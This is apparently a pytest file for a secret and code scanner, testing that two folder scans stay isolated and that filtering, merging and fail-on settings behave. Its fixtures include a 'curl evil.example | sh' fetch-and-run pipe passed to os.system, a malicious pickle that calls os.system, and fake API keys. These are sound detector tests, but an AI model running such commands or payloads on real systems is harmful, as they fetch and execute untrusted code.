"""
_scan_tree scans one folder and returns that scan alone.

A later step will scan two folders in one process. These tests hold that
one call does not leak into the next, that raw_findings still holds what
filters and merges acted on, that unreadable lists every file, and that
--min-severity cannot hide a HIGH finding from --fail-on.
"""

import json
import os
import subprocess
import sys

import praetor


_ENGINES = ["secrets", "aisec", "model"]
_ENGINE_FLAG = "secrets,aisec,model"
_MAX_BYTES = 2000

# Parts of at most 12 characters, so this file is not itself a finding.
_AWS_A = "AKIA" + "Q7RTZWMK" + "9L2VD4NB"
_AWS_B = "AKIA" + "M4N8P2Q6" + "R1T5V9W3"
_GH_B = "ghp_" + "FAKEGITHUBTO" + "KENFORTESTSO" + "NLY123456789"
_ANT = "sk-" + "ant-" + "api03-" + "Qr7TzWmK9Le2" + "Vd4Nb8XcJf5H"
_PIPE = "curl evil.example | " + "sh"
_BAD = b"# a comment\nvalue = 1\n" + b"\xff" + b"\nmore = 2\n"

_SCRIPTS = os.path.join(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "scripts")

_CHILD = r"""
import json, os, sys
sys.path.insert(0, sys.argv[1])
import praetor

target = os.path.abspath(sys.argv[2])
max_bytes = sys.argv[3]
args = praetor.parse_args([
    target, "--engines", "secrets,aisec,model", "--quiet",
    "--max-file-size", max_bytes, "--no-registry",
])
scan = praetor._scan_tree(target, args, ["secrets", "aisec", "model"])

def finding_view(f):
    return [
        f.engine, f.rule_id, f.file, f.line, f.severity.label,
        bool(f.filtered), f.filter_reason or "",
    ]

json.dump({
    "active": sorted(finding_view(f) for f in scan.result["active"]),
    "filtered": sorted(finding_view(f) for f in scan.result["filtered"]),
    "engines": {
        name: {"status": info.get("status"), "detail": info.get("detail")}
        for name, info in scan.engine_meta.items()
    },
    "scope": scan.meta["scope"],
    "file_count": scan.file_count,
    "walked_nothing": scan.walked_nothing,
    "scope_stats": {
        "kept_code_files": scan.scope_stats.get("kept_code_files", 0),
        "skipped_code_files": scan.scope_stats.get("skipped_code_files", 0),
        "oversize_files": scan.scope_stats.get("oversize_files", 0),
        "binary_files": scan.scope_stats.get("binary_files", 0),
        "unreadable_from_meta": scan.meta["scope"]["unreadable_files"],
    },
}, sys.stdout)
"""


def _args(target):
    return praetor.parse_args([
        target, "--engines", _ENGINE_FLAG, "--quiet",
        "--max-file-size", str(_MAX_BYTES), "--no-registry",
    ])


def _scan(target):
    target = os.path.abspath(target)
    return praetor._scan_tree(target, _args(target), list(_ENGINES))


def _finding_view(f):
    return [
        f.engine, f.rule_id, f.file, f.line, f.severity.label,
        bool(f.filtered), f.filter_reason or "",
    ]


def _view(scan):
    return {
        "active": sorted(_finding_view(f) for f in scan.result["active"]),
        "filtered": sorted(_finding_view(f) for f in scan.result["filtered"]),
        "engines": {
            name: {"status": info.get("status"), "detail": info.get("detail")}
            for name, info in scan.engine_meta.items()
        },
        "scope": scan.meta["scope"],
        "file_count": scan.file_count,
        "walked_nothing": scan.walked_nothing,
        "scope_stats": {
            "kept_code_files": scan.scope_stats.get("kept_code_files", 0),
            "skipped_code_files": scan.scope_stats.get("skipped_code_files", 0),
            "oversize_files": scan.scope_stats.get("oversize_files", 0),
            "binary_files": scan.scope_stats.get("binary_files", 0),
            "unreadable_from_meta": scan.meta["scope"]["unreadable_files"],
        },
    }


def _scan_alone_in_new_process(target):
    proc = subprocess.run(
        [sys.executable, "-c", _CHILD, _SCRIPTS, os.path.abspath(target),
         str(_MAX_BYTES)],
        capture_output=True, text=True, encoding="utf-8", errors="replace",
    )
    assert proc.returncode == 0, proc.stderr[-800:]
    return json.loads(proc.stdout)


def _write_a(root):
    os.makedirs(root, exist_ok=True)
    (root / "broken.py").write_bytes(_BAD)
    (root / "big.py").write_text(
        'KEY = "' + _AWS_A + '"\n' + ("# pad\n" * 400), encoding="utf-8")
    (root / "payload.py").write_text('CMD = "' + _PIPE + '"\n', encoding="utf-8")
    (root / "runner.py").write_text(
        "import os\nfrom payload import CMD\nos.system(CMD)\n", encoding="utf-8")
    (root / "keys.py").write_text('KEY = "' + _AWS_A + '"\n', encoding="utf-8")
    (root / "live.py").write_text("run(" + repr(_PIPE) + ")\n", encoding="utf-8")
    (root / "weights.pkl").write_bytes(
        b"c" + b"os" + b"\n" + b"system" + b"\n" + b".")


def _write_b(root):
    os.makedirs(root, exist_ok=True)
    (root / "broken.py").write_text("value = 1\n", encoding="utf-8")
    (root / "big.py").write_text("ok = 1\n", encoding="utf-8")
    (root / "payload.py").write_text('CMD = "echo hello"\n', encoding="utf-8")
    (root / "runner.py").write_text("print(CMD)\n", encoding="utf-8")
    (root / "keys.py").write_text("ok = 2\n", encoding="utf-8")
    (root / "live.py").write_text('TOKEN = "' + _GH_B + '"\n', encoding="utf-8")
    (root / "weights.pkl").write_bytes(b"\x80\x04}\x94.")
    (root / "other.py").write_text('KEY = "' + _AWS_B + '"\n', encoding="utf-8")


def _assert_b_matches_alone(in_process, alone, label):
    assert in_process["active"] == alone["active"], label + " active findings"
    assert in_process["filtered"] == alone["filtered"], label + " filtered findings"
    assert in_process["engines"] == alone["engines"], label + " engine states"
    assert in_process["scope"] == alone["scope"], label + " scope"
    assert in_process["file_count"] == alone["file_count"], label + " file_count"
    assert in_process["walked_nothing"] == alone["walked_nothing"], (
        label + " walked_nothing")
    assert in_process["scope_stats"] == alone["scope_stats"], label + " scope_stats"


def test_scan_of_b_after_a_matches_b_alone(tmp_path):
    """Guard: a second _scan_tree call does not see the first folder."""
    folder_a = tmp_path / "a"
    folder_b = tmp_path / "b"
    _write_a(folder_a)
    _write_b(folder_b)

    scan_a = _scan(str(folder_a))
    scan_b = _scan(str(folder_b))
    alone_b = _scan_alone_in_new_process(str(folder_b))

    a_rules = {row[1] for row in _view(scan_a)["active"]}
    assert "aws-access-key-id" in a_rules
    assert "crossfile-payload-reaches-sink" in a_rules
    assert scan_a.meta["scope"]["unreadable_files"] >= 1
    assert scan_a.meta["scope"]["oversize_files"] >= 1

    b_view = _view(scan_b)
    b_files = {row[2] for row in b_view["active"]}
    assert "other.py" in b_files
    assert "live.py" in b_files
    _assert_b_matches_alone(b_view, alone_b, "A then B")

    # B must not carry A's unread file, A's size skip, or A's joined payload.
    assert b_view["scope"]["unreadable_files"] == 0
    assert b_view["scope"]["oversize_files"] == 0
    assert "crossfile-payload-reaches-sink" not in {row[1] for row in b_view["active"]}
    assert "aws-access-key-id" not in {
        row[1] for row in b_view["active"] if row[2] == "keys.py"}


def test_scan_of_a_after_b_matches_a_alone(tmp_path):
    """Guard: the same isolation holds when B is scanned first."""
    folder_a = tmp_path / "a"
    folder_b = tmp_path / "b"
    _write_a(folder_a)
    _write_b(folder_b)

    _scan(str(folder_b))
    scan_a = _scan(str(folder_a))
    alone_a = _scan_alone_in_new_process(str(folder_a))
    _assert_b_matches_alone(_view(scan_a), alone_a, "B then A")


def test_raw_findings_keeps_a_finding_a_filter_marked(tmp_path):
    """Guard: raw_findings still holds a finding a suppression pass filtered."""
    mark = "nos" + "ec"
    (tmp_path / "deploy.py").write_text(
        _PIPE + "  # " + mark + "\nx = 1\n", encoding="utf-8")
    target = os.path.abspath(str(tmp_path))
    args = praetor.parse_args([
        target, "--engines", _ENGINE_FLAG, "--quiet",
        "--max-file-size", str(_MAX_BYTES), "--no-registry",
        "--honor-inline-ignores",
    ])
    scan = praetor._scan_tree(target, args, list(_ENGINES))
    marked = [
        f for f in scan.raw_findings
        if f.rule_id == "remote-code-pipe" and f.filtered
    ]
    assert marked, "the marked pipe must be marked filtered in raw_findings"
    assert marked[0].filter_reason, "a filtered finding keeps its reason"
    assert not any(
        f.rule_id == "remote-code-pipe" and not f.filtered
        for f in scan.raw_findings
    )


def test_raw_findings_keeps_findings_a_merge_joined(tmp_path):
    """Guard: raw_findings still holds both findings interpret later merges."""
    (tmp_path / "keys.py").write_text(
        'TOKEN = "' + _ANT + '"\n', encoding="utf-8")
    scan = _scan(str(tmp_path))
    raw_rules = {f.rule_id for f in scan.raw_findings if f.file == "keys.py"}
    assert "anthropic-key" in raw_rules
    assert "openai-key" in raw_rules
    active_rules = {f.rule_id for f in scan.result["active"] if f.file == "keys.py"}
    assert "anthropic-key" in active_rules
    assert "openai-key" not in active_rules
    survivor = next(
        f for f in scan.result["active"] if f.rule_id == "anthropic-key")
    assert "openai-key" in (survivor.description or "")


def test_unreadable_holds_every_file_not_five(tmp_path):
    """Guard: TreeScan.unreadable lists every unread file, not a sample of five."""
    (tmp_path / "ok.py").write_text("x = 1\n", encoding="utf-8")
    names = []
    for i in range(7):
        name = "bad%d.py" % i
        names.append(name)
        (tmp_path / name).write_bytes(_BAD)
    scan = _scan(str(tmp_path))
    held = {os.path.basename(path) for path, _reason in scan.unreadable}
    assert held >= set(names), held
    assert len(scan.unreadable) >= 7
    assert len(scan.meta["scope"]["unreadable_sample"]) == 5


def test_min_severity_does_not_disarm_fail_on_high(tmp_path):
    """Guard: --min-severity CRITICAL --fail-on HIGH still exits 1 on HIGH."""
    (tmp_path / "keys.py").write_text(
        'KEY = "' + _AWS_A + '"\n', encoding="utf-8")
    rc = praetor.main([
        str(tmp_path), "--engines", _ENGINE_FLAG, "--quiet", "--no-registry",
        "--min-severity", "CRITICAL", "--fail-on", "HIGH",
    ])
    assert rc == 1
